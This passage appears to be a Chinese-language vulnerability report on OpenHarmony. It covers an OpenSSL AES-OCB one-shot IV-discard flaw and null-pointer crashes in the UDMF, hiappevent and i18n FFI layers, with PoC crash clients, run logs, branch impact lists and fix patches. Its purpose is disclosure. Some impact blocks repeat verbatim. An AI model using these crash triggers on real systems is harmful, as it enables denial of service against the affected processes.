 *      ——IV 丢弃的最纯粹观测：one-shot 从未走过任何 streaming 调用，
 *      修复前其加密 Offset 为 0，密文必然不同。
 *   S2 AAD 走 streaming、body 走 one-shot（上游修复测试描述的自然
 *      调用形态），两侧 body 后都正确 Final 再取 tag。
 * 判读：原版构建至少一个场景 ct/tag 不一致（缺陷观测，退出码 1）；
 *       补丁版两场景全一致（退出码 0）。
 */
#include <stdio.h>
#include <string.h>
#include <openssl/evp.h>

typedef struct { unsigned char ct[64]; unsigned char tag[16]; int ok; } Result;

static Result run(int oneshot_body, int with_aad)
{
    Result r = {{0}, {0}, 1};
    unsigned char key[32], iv[12], aad[16], pt[64], tmp[16];
    for (int i = 0; i < 32; i++) key[i] = (unsigned char)(i + 1);
    for (int i = 0; i < 12; i++) iv[i] = (unsigned char)(0xA0 + i);
    for (int i = 0; i < 16; i++) aad[i] = (unsigned char)(0x10 + i);
    for (int i = 0; i < 64; i++) pt[i] = (unsigned char)(i);

    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    int len = 0, flen = 0;
    if (EVP_EncryptInit_ex(ctx, EVP_aes_256_ocb(), NULL, NULL, NULL) != 1
        || EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_AEAD_SET_IVLEN, 12, NULL) != 1
        || EVP_EncryptInit_ex(ctx, NULL, NULL, key, iv) != 1) {
        r.ok = 0; EVP_CIPHER_CTX_free(ctx); return r;
    }
    if (with_aad && EVP_EncryptUpdate(ctx, NULL, &len, aad, sizeof(aad)) != 1) {
        r.ok = 0; EVP_CIPHER_CTX_free(ctx); return r;
    }
    if (oneshot_body) {
        if (EVP_Cipher(ctx, r.ct, pt, sizeof(pt)) != (int)sizeof(pt)) {
            r.ok = -1; EVP_CIPHER_CTX_free(ctx); return r;
        }
    } else {
        if (EVP_EncryptUpdate(ctx, r.ct, &len, pt, sizeof(pt)) != 1) {
            r.ok = -2; EVP_CIPHER_CTX_free(ctx); return r;
        }
    }
    /* AEAD 收尾（tag 就绪）——两条路径统一走 Final */
    if (EVP_EncryptFinal_ex(ctx, tmp, &flen) != 1) {
        r.ok = -3; EVP_CIPHER_CTX_free(ctx); return r;
    }
    if (EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_AEAD_GET_TAG, 16, r.tag) != 1) {
        r.ok = -4;
    }
    EVP_CIPHER_CTX_free(ctx);
    return r;
}

static int scenario(int with_aad, const char *name)
{
    Result a = run(1, with_aad), b = run(0, with_aad);
    if (a.ok != 1 || b.ok != 1) {
        printf("%s SETUP_FAIL %d/%d\n", name, a.ok, b.ok);
        return 2;
    }
    int ct_eq = memcmp(a.ct, b.ct, sizeof(a.ct)) == 0;
    int tag_eq = memcmp(a.tag, b.tag, sizeof(a.tag)) == 0;
    printf("%s ct=%s tag=%s\n", name, ct_eq ? "SAME" : "DIFF", tag_eq ? "SAME" : "DIFF");
    return (ct_eq && tag_eq) ? 0 : 1;
}

int main(void)
{
    int s1 = scenario(0, "S1_noAAD_body_oneshot_vs_streaming");
    int s2 = scenario(1, "S2_AADstream_body_oneshot_vs_streaming");
    if (s1 == 0 && s2 == 0) {
        printf("VERDICT: OK (one-shot respects IV in both shapes)\n");
        return 0;
    }
    printf("VERDICT: VULNERABLE (one-shot output differs from streaming — IV discarded, effective nonce 0)\n");
    return 1;
}

```

**PoC 使用方法**：
运行级：./poc_orig：同一 (key, iv) 下 body 分别经 EVP_Cipher()（one-shot）与 EVP_CipherUpdate/Final（streaming）加密——S1（无 AAD，one-shot 为首次数据调用）原版 ct=DIFF tag=DIFF（one-shot 实际以 nonce-0 加密、丢弃调用方 IV）；S2（AAD 先 streaming）原版 SAME（佐证机理：仅 one-shot 为首次数据调用时 IV 被丢弃）；应用 `patches/openssl_ocb_oneshot_iv_discard.patch` 重建 → 两场景全 SAME（修复生效）。

### 4. 影响分析

**影响的代码模块**：third_party/openssl

**影响的功能模块**：openssl

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 master 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 843c9b94（`patches/openssl_ocb_oneshot_iv_discard.patch` 为窄化版，对 OH 检出
git apply --check 直接通过）：aes_ocb_cipher() 处理数据前检查
key_set 并调用 update_iv() 刷入缓冲 IV。建议同步引入上游配套
测试（one-shot 与 streaming 交叉往返矩阵）。临时缓解：应用侧
避免对 AES-OCB 使用 EVP_Cipher() 一次性接口，改用
EVP_EncryptUpdate/EVP_EncryptFinal_ex 序列（streaming 槽位不受
影响）；或升级至上游公告列出的修复版本。

**修复补丁**（`patches/openssl_ocb_oneshot_iv_discard.patch`）：
```diff
diff --git a/providers/implementations/ciphers/cipher_aes_ocb.c b/providers/implementations/ciphers/cipher_aes_ocb.c
index 1f6da4b212296..329d4bfa3e17c 100644
--- a/providers/implementations/ciphers/cipher_aes_ocb.c
+++ b/providers/implementations/ciphers/cipher_aes_ocb.c
@@ -498,6 +498,19 @@ static int aes_ocb_cipher(void *vctx, unsigned char *out, size_t *outl,
         return 0;
     }
 
+    /*
+     * Mirror the streaming handler: refuse if the key has not been set,
+     * and push the buffered IV into the OCB context before any data is
+     * processed.  Without this, CRYPTO_ocb128_encrypt/decrypt runs with
+     * Offset_0 = 0 regardless of the caller's IV -- catastrophic
+     * (key, nonce) reuse, and a subsequent EVP_*Final_ex() emits a tag
+     * that is a function of (key, iv) only.
+     */
+    if (!ctx->key_set || !update_iv(ctx)) {
+        ERR_raise(ERR_LIB_PROV, PROV_R_CIPHER_OPERATION_FAILED);
+        return 0;
+    }
+
     if (!aes_generic_ocb_cipher(ctx, in, out, inl)) {
         ERR_raise(ERR_LIB_PROV, PROV_R_CIPHER_OPERATION_FAILED);
         return 0;

```

补丁文件：`patches/openssl_ocb_oneshot_iv_discard.patch`（内容同上）。

---

## udmf-ffi-setproperties-null-tag

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/distributeddatamgr/udmf |
| 源码文件 | foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp |
| 关键行号 | [134] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
| 评级依据 | 本地 FFI 入口，空 tag 触发空指针解引用 |

> 源码片段（`foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp` 关键行号 [134]，摘自案例目录 `source_snippet.c`）：

```c
// unified_data_ffi.cpp:124-137 (interfaces/cj/src, build commit a4882ad7,
// per case.json oh_source.build_provenance). Line 134 is the candidate:
// properties.tag flows unchecked into Utils::MallocCString, whose const
// std::string& parameter builds std::string(nullptr) -> strlen(NULL).
void FfiUDMFSetProperties(int64_t unifiedDataId, CUnifiedDataProperties properties)
{
    auto data = FFIData::GetData<CUnifiedData>(unifiedDataId);
    if (data == nullptr) {
        return;
    }
    auto prop = data->unifiedData_->GetProperties();
    AAFwk::WantParams wantP;
    SetDataParameters(properties.extras, wantP);
    prop->extras = wantP;
    prop->tag = Utils::MallocCString(properties.tag);
    prop->shareOptions = UDMF::ShareOptions(properties.shareOptions);
    data->unifiedData_->SetProperties(prop);
}

```

### 2. 漏洞详细描述

FfiUDMFSetProperties 对 properties.tag 未判空即传入 Utils::MallocCString（形参 const std::string&，utils.cpp:18）——char* NULL 隐式构造 std::string(nullptr) → strlen(NULL) SIGSEGV。round-trip 自毁论据：FfiUDMFGetProperties 对空存储 tag 本来就返回 nullptr（MallocCString 对空 std::string 返回 nullptr），即 getter 的合法输出直接喂回 setter 必崩——可达性不依赖恶意调用者，正常 API 使用模式即触发。

**触发条件**：CUnifiedDataProperties { CArrParameters extras; char* tag; int64_t timestamp; int32_t shareOptions; }（interfaces/cj/include/unified_data_impl.h）

**影响路径**：FfiUDMFSetProperties（FFI 导出符号；CUnifiedDataProperties.tag 直传 Utils::MallocCString）

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony x86_64 CJ UDMF exported ABI.
 * ABI source: udmf interfaces/cj/include/unified_data_impl.h
 *   CParameters { int8_t valueType; char* key; void* value; int64_t size; }
 *   CArrParameters { CParameters* head; int64_t size; }
 *   CUnifiedDataProperties { CArrParameters extras; char* tag; int64_t timestamp; int32_t shareOptions; }
 * Type codes (interfaces/cj/src/unified_data_parameter_parse.cpp:34-39):
 *   I32_TYPE=0 I64_TYPE=1 DOUBLE_TYPE=2 BOOL_TYPE=3 STR_TYPE=4 UINT8_ARRAY_TYPE=5
 *
 * Candidate A (stale, expected falsified on this snapshot):
 *   SetDataParameters enters head+i loop — current code guards head==nullptr
 *   (unified_data_parameter_parse.cpp SetDataParameters first if-statement).
 * Candidate B (under test, expected crash):
 *   FfiUDMFSetProperties -> prop->tag = Utils::MallocCString(properties.tag)
 *   (interfaces/cj/src/unified_data_ffi.cpp FfiUDMFSetProperties body);
 *   MallocCString takes const std::string& (interfaces/cj/src/utils.cpp:18),
 *   so tag==NULL constructs std::string(nullptr) -> strlen(NULL) SIGSEGV.
 *   Note FfiUDMFGetProperties returns tag=nullptr for an empty stored tag,
 *   i.e. the getter's own output is not valid setter input (round-trip crash).
 * Prerequisite: FfiUDMFUnifiedDataConstructor() must return a valid id.
 * No target implementation is copied into this client.
 *
 * Case matrix (sequential single process; the crash case is placed last so
 * earlier cases' done-markers give crash attribution):
 *   0  extras{valid 1 param I32, size=1} + tag="rt-tag"   control
 *   1  extras{head=NULL, size=3}          + tag="rt-tag"  stale candidate
 *   2  extras{head=NULL, size=0}          + tag="rt-tag"  zero-size control
 *   3  extras{valid 1 param I32, size=1}  + tag=NULL      candidate B
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef struct { int8_t valueType; char *key; void *value; int64_t size; } CParameters;
typedef struct { CParameters *head; int64_t size; } CArrParameters;
typedef struct {
    CArrParameters extras;
    char *tag;
    int64_t timestamp;
    int32_t shareOptions;
} CUnifiedDataProperties;

_Static_assert(sizeof(void *) == 8, "x86_64 caller required");

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    if (argc != 2) return 2;
    void *library = dlopen(argv[1], RTLD_NOW | RTLD_LOCAL);
    if (!library) { fprintf(stderr, "load_error=%s\n", dlerror()); return 3; }

    int64_t (*constructor)(void) =
        (int64_t (*)(void))dlsym(library, "FfiUDMFUnifiedDataConstructor");
    void (*set_props)(int64_t, CUnifiedDataProperties) =
        (void (*)(int64_t, CUnifiedDataProperties))dlsym(library, "FfiUDMFSetProperties");
    if (!constructor || !set_props) { fputs("missing UDMF export\n", stderr); return 4; }

    puts("stage=env_probe start");
    int64_t data_id = constructor();
    printf("stage=env_probe constructor id=%lld\n", (long long)data_id);
    if (data_id <= 0) { puts("stage=env_probe failed"); return 10; }
    puts("stage=env_probe ok");

    CParameters valid_param = { 0 /*I32_TYPE*/, "k0", NULL, 0 };
    int32_t valid_val = 42;
    valid_param.value = &valid_val;

    const struct {
        CUnifiedDataProperties props;
        const char *name;
    } cases[] = {
        { { { &valid_param, 1 },  "rt-tag", 0, 1 }, "valid_control" },
        { { { NULL, 3 },           "rt-tag", 0, 1 }, "null_head_size3_stale_candidate" },
        { { { NULL, 0 },           "rt-tag", 0, 1 }, "null_head_size0_control" },
        { { { &valid_param, 1 },  NULL,     0, 1 }, "null_tag_candidate" },
    };

    for (size_t k = 0; k < sizeof(cases) / sizeof(cases[0]); k++) {
        printf("case=%zu name=%s start head=%p tag=%s size=%lld\n", k, cases[k].name,
               (void *)cases[k].props.extras.head,
               cases[k].props.tag ? cases[k].props.tag : "(null)",
               (long long)cases[k].props.extras.size);
        set_props(data_id, cases[k].props);
        printf("case=%zu name=%s done\n", k, cases[k].name);
    }
    puts("malformed_matrix=completed_no_crash");
    return 0;
}

```

**PoC 使用方法**：
真库运行级：libcj_unified_data_channel_ffi.z.so（官方完整树构建，317/317 全绿，sha256 773867c9...213ee59）dlopen 驱动 tools/validation_cases/udmf_null_tag.c：case0-2 对照/证伪 不崩（含旧候选 extras.head=NULL 证伪）；case3（tag=NULL）→ SIGSEGV（run.exit=139）；gdb add-symbol-file 符号化 #0 strlen → #3 FfiUDMFSetProperties（unified_data_ffi.cpp:134）。evidence zip sha256 a70accc9...14df（run1+run2+MANIFEST）。

### 4. 影响分析

**影响的代码模块**：foundation/distributeddatamgr/udmf

**影响的功能模块**：udmf

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 2 = 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

FfiUDMFSetProperties 对 properties.tag 判空（tag != nullptr ? Utils::MallocCString(...) : 空串语义），或 Utils::MallocCString 增加 const char* 判空重载（与 UDMF_REAL_LIBRARY_CONFIRM_20261009.md 后续节一致）；同步核查同文件其余直传点。

**修复补丁**（原件 `cases/udmf_ffi_setproperties_null_tag/patch.diff`；`patches/udmf_ffi_setproperties_null_tag.patch` 为同内容镜像）：

```diff
# 修复建议补丁（udmf_ffi_setproperties_null_tag）
# 口径：FfiUDMFSetProperties 对 properties.tag 判空；或为 Utils::MallocCString增加 const char* 判空重载（工单给了两个可选口径，本补丁取入口判空）。
# 基线：/home/beichen/oh 官方完整树对应仓（见 case.json oh_source）
# 生成：2026-10-17，由原始源文件机械生成（scratch 副本编辑，树内文件未动）
--- a/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp
+++ b/foundation/distributeddatamgr/udmf/interfaces/cj/src/unified_data_ffi.cpp
@@ -131,7 +131,9 @@
     AAFwk::WantParams wantP;
     SetDataParameters(properties.extras, wantP);
     prop->extras = wantP;
-    prop->tag = Utils::MallocCString(properties.tag);
+    // tag 为 CJ 侧可空字符串：空指针按空串语义，防 std::string(nullptr) 崩溃
+    // （round-trip 论据：GetProperties 对空 tag 本就返回 nullptr）
+    prop->tag = properties.tag != nullptr ? Utils::MallocCString(properties.tag) : "";
     prop->shareOptions = UDMF::ShareOptions(properties.shareOptions);
     data->unifiedData_->SetProperties(prop);
 }
```

---

## hiappevent-cj-params-null-head

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/hiviewdfx/hiappevent |
| 源码文件 | base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp |
| 关键行号 | [136, 160]（AddParams2EventPack）、[205, 208]（FfiOHOSHiAppEventWrite）、[414, 417]（FfiOHOSHiAppEventSetEventParam） |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
| 评级依据 | 本地 FFI 入口，调用方构造的数组描述符未校验，空指针解引用；影响限于调用进程 |

```c
void AddParams2EventPack(const CArrParameters& params, std::shared_ptr<AppEventPack> appEventPack_)
{
    for (int i = 0; i < params.size; i++) {
        auto head = params.head + i;
        switch (head->valueType) {                 // params.head 未判空
            case INT32_VALUE:
                appEventPack_->AddParam(std::string(head->key), *(static_cast<int32_t*>(head->value)));
                //                                        head->value 亦未判空
```

### 2. 漏洞详细描述

两个 CJ FFI 导出入口把调用方按值传入的 `CArrParameters` 原样转交给 `AddParams2EventPack()`：

```c
int FfiOHOSHiAppEventWrite(CAppEventInfo info)        // :205
    AddParams2EventPack(info.cArrParamters, appEventPack_);

int32_t FfiOHOSHiAppEventSetEventParam(CArrParameters eventParams, ...)   // :414
    AddParams2EventPack(eventParams, appEventPack_);
```

`CArrParameters` 的布局完全由调用方决定（`common.h:27-37`）：

```c
struct CParameters    { uint8_t valueType; char* key; void* value; int64_t size; };
struct CArrParameters { CParameters* head; int64_t size; };
```

全链路没有任何一处要求「`size > 0` 时 `head` 非空」。构造 `{ head = NULL, size = 1 }` 即在循环第一次迭代时对空指针取 `valueType`。

**触发条件**：调用 `FfiOHOSHiAppEventSetEventParam` 或 `FfiOHOSHiAppEventWrite`，参数数组 `size >= 1` 且 `head == NULL`；或 `head` 非空但 `head->value == NULL`（`*(static_cast<int32_t*>(head->value))` 同样无判空）。

**同类证据**：这一形态在本树中已是第三次出现——`kv_store` 的 `distributed_kv_store_impl.cpp:374`（`CArrEntry.head`）与 `ipc` 的 `message_sequence_impl.cpp:367` 均已在真实 `.so` 上复现为 SIGSEGV。本条与它们是同型的第三处，只是宿主组件不同。

### 3. PoC 源代码

```c
/* 按导出 C ABI 直接构造参数描述符；无需树内头文件。
 * trigger：head=NULL, size=1 → AddParams2EventPack 首轮解引用空指针
 * control：同结构但 head 指向真实元素 → 正常返回 */
typedef struct { uint8_t valueType; char *key; void *value; int64_t size; } CParameters;
typedef struct { CParameters *head; int64_t size; } CArrParameters;

int32_t (*set_event_param)(CArrParameters, char *, char *) =
    dlsym(lib, "FfiOHOSHiAppEventSetEventParam");

CParameters one = {.valueType = 1, .key = "k", .value = &value, .size = 0};
CArrParameters params = { .head = trigger ? NULL : &one, .size = 1 };
set_event_param(params, "domain", "name");
```

完整可编译客户端见 `cases/hiappevent_cj_params_null_head/poc.c`。

**运行结果（2026-12-11，重建库）**：本树不出产 `cj_hiappevent_ffi`，按树内 clang + musl sysroot 把 `frameworks/cj/ffi/src` 下全部 5 个源文件编成 `libcj_hiappevent_ffi_rt.so`，链接 `cj_bind_ffi`、`libhilog.so`、`libhiappevent_base.z.so` 后在 musl 加载器下执行：

```
control: case=params_control head=0x7ffedbc3b590 size=1 -> returned=0
trigger: case=params_trigger head=0 size=1 -> Segmentation fault (core dumped)
```

触发组打印了调用前的行（`printf` 后 `fflush`），**没有**打印 `returned` 行——崩溃发生在 `FfiOHOSHiAppEventSetEventParam` 内部，即 `AddParams2EventPack` 的循环首轮对 `params.head` 取 `valueType`。证据：`tools/harness/repro/hiappevent_cj/evidence/{control,trigger}.log`。

**过程中定位到的三个真实障碍**（都写进了构建脚本注释）：其一，本侧需加 `-fno-rtti` 与树内 c_utils 对齐，否则要求 `_ZTIN4OHOS7RefBaseE` 而树里不产生；其二，编译期不可用 `-fvisibility=hidden`，否则 `CJFFIFnInvoker::GetInstance` 被藏、加载失败；其三也是最关键的一条——**必须编入全部源文件消除未解析符号**，因为 musl 的 `dlopen` 在目标库哈希表里查找失败时会越界读而崩溃，此前"加载即崩、栈已损坏"的真因就在这里，与缺陷本身无关。

### 4. 影响分析

- **影响模块**：`base/hiviewdfx/hiappevent` 的 CJ FFI 导出层（`FfiOHOSHiAppEventWrite`、`FfiOHOSHiAppEventSetEventParam`）。
- **影响功能**：使用 CJ（仓颉）语言调用 HiAppEvent 打点/自定义事件参数的场景。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1 未引入（`frameworks` 仅 js/native，无 cj 目录）；v5.0、v5.1、v6.0、v7.0、master 均在位（`AddParams2EventPack` 循环内 `params.head + i` 无 head 判空）。
- **严重程度**：CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5（Medium）。攻击者需能在同进程内调用 FFI，成功利用导致进程崩溃（可用性影响），不涉及权限提升或数据泄露。

### 5. 修复建议

在 `AddParams2EventPack` 入口加前置校验，并在循环内对 `key`/`value` 判空（补丁见 `cases/hiappevent_cj_params_null_head/patch.diff`）：

```c
if (params.size < 0) { LOGE("invalid params size"); return; }
if (params.size > 0 && params.head == nullptr) { LOGE("params head is null"); return; }
for (int i = 0; i < params.size; i++) {
    auto head = params.head + i;
    if (head->key == nullptr || head->value == nullptr) continue;
    ...
}
```

---

## i18n-cj-ffi-null-cstr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/global/i18n |
| 源码文件 | base/global/i18n/interfaces/cj/src/（8 个文件，14 个导出入口） |
| 关键行号 | i18n_ffi.cpp:52-56（代表点）；清单见下表 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
| 评级依据 | 本地 FFI 入口，调用方可控的 char* 未判空即构造 std::string，空指针解引用；影响限于调用进程 |

```c
bool FfiOHOSIsRTL(char* locale)                      // i18n_ffi.cpp:52
{
    bool isRTL = LocaleConfig::IsRTL(std::string(locale));   // locale 未判空
    return isRTL;
}
```

### 2. 漏洞详细描述

i18n 的 CJ FFI 导出层把调用方传入的 `char*` 直接交给 `std::string` 构造，入口处没有任何空指针校验。`std::string(const char*)` 要求实参非空，libstdc++ 的实现会先做一次 `strlen`，因此传 `NULL` 表现为在构造函数内部解引用空指针。

14 个入口全部同型，逐个列出：

| # | 入口 | 文件 | 行 |
|---|---|---|---|
| 1 | `FfiI18nIndexUtilAddLocale` | i18n_index_util_ffi.cpp | 56 |
| 2 | `FfiI18nIndexUtilConstructor` | i18n_index_util_ffi.cpp | 36 |
| 3 | `FfiI18nIndexUtilGetIndex` | i18n_index_util_ffi.cpp | 66 |
| 4 | `FfiI18nPhoneNumberFormatFormat` | i18n_phone_number_format_ffi.cpp | 63 |
| 5 | `FfiI18nPhoneNumberFormatGetLocationName` | i18n_phone_number_format_ffi.cpp | 81 |
| 6 | `FfiI18nPhoneNumberFormatIsValidNumber` | i18n_phone_number_format_ffi.cpp | 72 |
| 7 | `FfiI18nSystemIsSuggested` | i18n_system_ffi.cpp | 64、66 |
| 8 | `FfiI18nTimezoneGetDisplayName` | i18n_timezone_ffi.cpp | 88、92 |
| 9 | `FfiI18nUtilGetThreeLetterLanguage` | i18n_util_ffi.cpp | 199 |
| 10 | `FfiI18nUtilGetThreeLetterRegion` | i18n_util_ffi.cpp | 211 |
| 11 | `FfiI18nUtilUnitConvert` | i18n_util_ffi.cpp | 112 |
| 12 | `FfiOHOSCalendarSetTimeZone` | i18n_calendar_ffi.cpp | 195 |
| 13 | `FfiOHOSEntityFindEntityInfo` | i18n_entity_ffi.cpp | 51 |
| 14 | `FfiOHOSIsRTL` | i18n_ffi.cpp | 54 |

**触发条件**：调用任一入口并把 `char*` 形参传 `NULL`。例：`FfiOHOSIsRTL(NULL)`。

**为何算一处而非十四处**：缺陷模式、触发方式、修复手段完全相同，区别只在宿主函数名。按一处案例归档、逐点列出，不重复计数。

**计数更正**：初版按检测器输出记为 21 处 / 17 个入口；后修正判空正则（原正则只认大写 `NULL`，漏判 `nullptr` 与 `== 0` 形式）后复核为 **18 处 / 14 个入口**，剔除 3 个实际已判空的入口（`FfiOHOSGetCalendar`、`FfiI18nPhoneNumberFormatConstructor`、`FfiI18nUtilGetTimePeriodName`）。

### 3. PoC 源代码

```c
bool (*is_rtl)(char *) = (bool (*)(char *))dlsym(lib, "FfiOHOSIsRTL");
char *locale = trigger ? NULL : "ar";
bool result = is_rtl(locale);          // trigger：std::string(NULL) → SIGSEGV
```

完整客户端见 `cases/i18n_cj_ffi_null_cstr/poc.c`。

**运行结果（2026-12-11，重建库）**：`cj_i18n_ffi` 不在本产品 parts 清单内，`build.sh` 也无法重生成 `out/x86_64_virt`（其 SDK 步骤在 `ndk.gni` 失败，属本树既有问题）。改为用树内 clang + musl sysroot 单独编译 `interfaces/cj/src/i18n_ffi.cpp`，链接已构建的 `libintl_util.z.so`，在 musl 加载器下执行：

```
control: case=i18n_isrtl_control arg=ar   -> returned=1   （阿拉伯语为 RTL，正常）
trigger: case=i18n_isrtl_trigger arg=NULL -> Segmentation fault (core dumped)
```

`std::string(NULL)` 在构造函数的 `strlen` 处解引用空指针，与源码推断一致。证据：`tools/harness/repro/i18n_cj/evidence/{control,trigger}.log`。**层级为「重建库（部分目标）」**——只编译了导出该函数的 `i18n_ffi.cpp`，不是完整 `cj_i18n_ffi`（后者还含 calendar/entity/index/phone_format/normalizer/timezone 及 napi、ces、protobuf 依赖）。

### 4. 影响分析

- **影响模块**：`base/global/i18n` 的 CJ FFI 导出层（8 个文件）。
- **影响功能**：日历、时区、索引器、电话号码格式化、实体识别、单位换算等 17 个 i18n 能力，凡以 CJ 语言调用者皆受影响。
- **影响版本**（2026-12-16 分支实证，详见 `IMPACT_MATRIX.md`）：v4.1 未引入（`interfaces` 仅 js/native）；v5.0 仅有 mock（`interfaces/cj/i18n_ffi.cpp` 1305 字节，唯一导出 `FfiOHOSGetAppPreferredLanguage`，无 14 个受影响入口）；v5.1、v6.0、v7.0、master 在位（`i18n_ffi.cpp` L52-54 `FfiOHOSIsRTL` → `std::string(locale)` 无判空）。
- **严重程度**：CVSS 3.1 `AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H` = 5.5（Medium）。同进程内可调用 FFI 者可使目标进程崩溃，不涉及权限提升或数据泄露。

### 5. 修复建议

14 个入口逐点判空容易遗漏，建议在 FFI 层统一用宏（补丁见 `cases/i18n_cj_ffi_null_cstr/patch.diff`）：

```c
#define CHECK_NULL_RETURN(value, ret) \
    do { if ((value) == nullptr) return (ret); } while (0)

bool FfiOHOSIsRTL(char* locale)
{
    CHECK_NULL_RETURN(locale, false);
    return LocaleConfig::IsRTL(std::string(locale));
}
```

---

## webview-cj-ffi-null-cstr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/web/webview |
| 源码文件 | base/web/webview/interfaces/kits/cj/src/（4 个文件，13 个导出入口） |
| 关键行号 | geolocation_permission_ffi.cpp:31-46；web_data_base_ffi.cpp:32-56；webview_ffi.cpp 12 处 |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
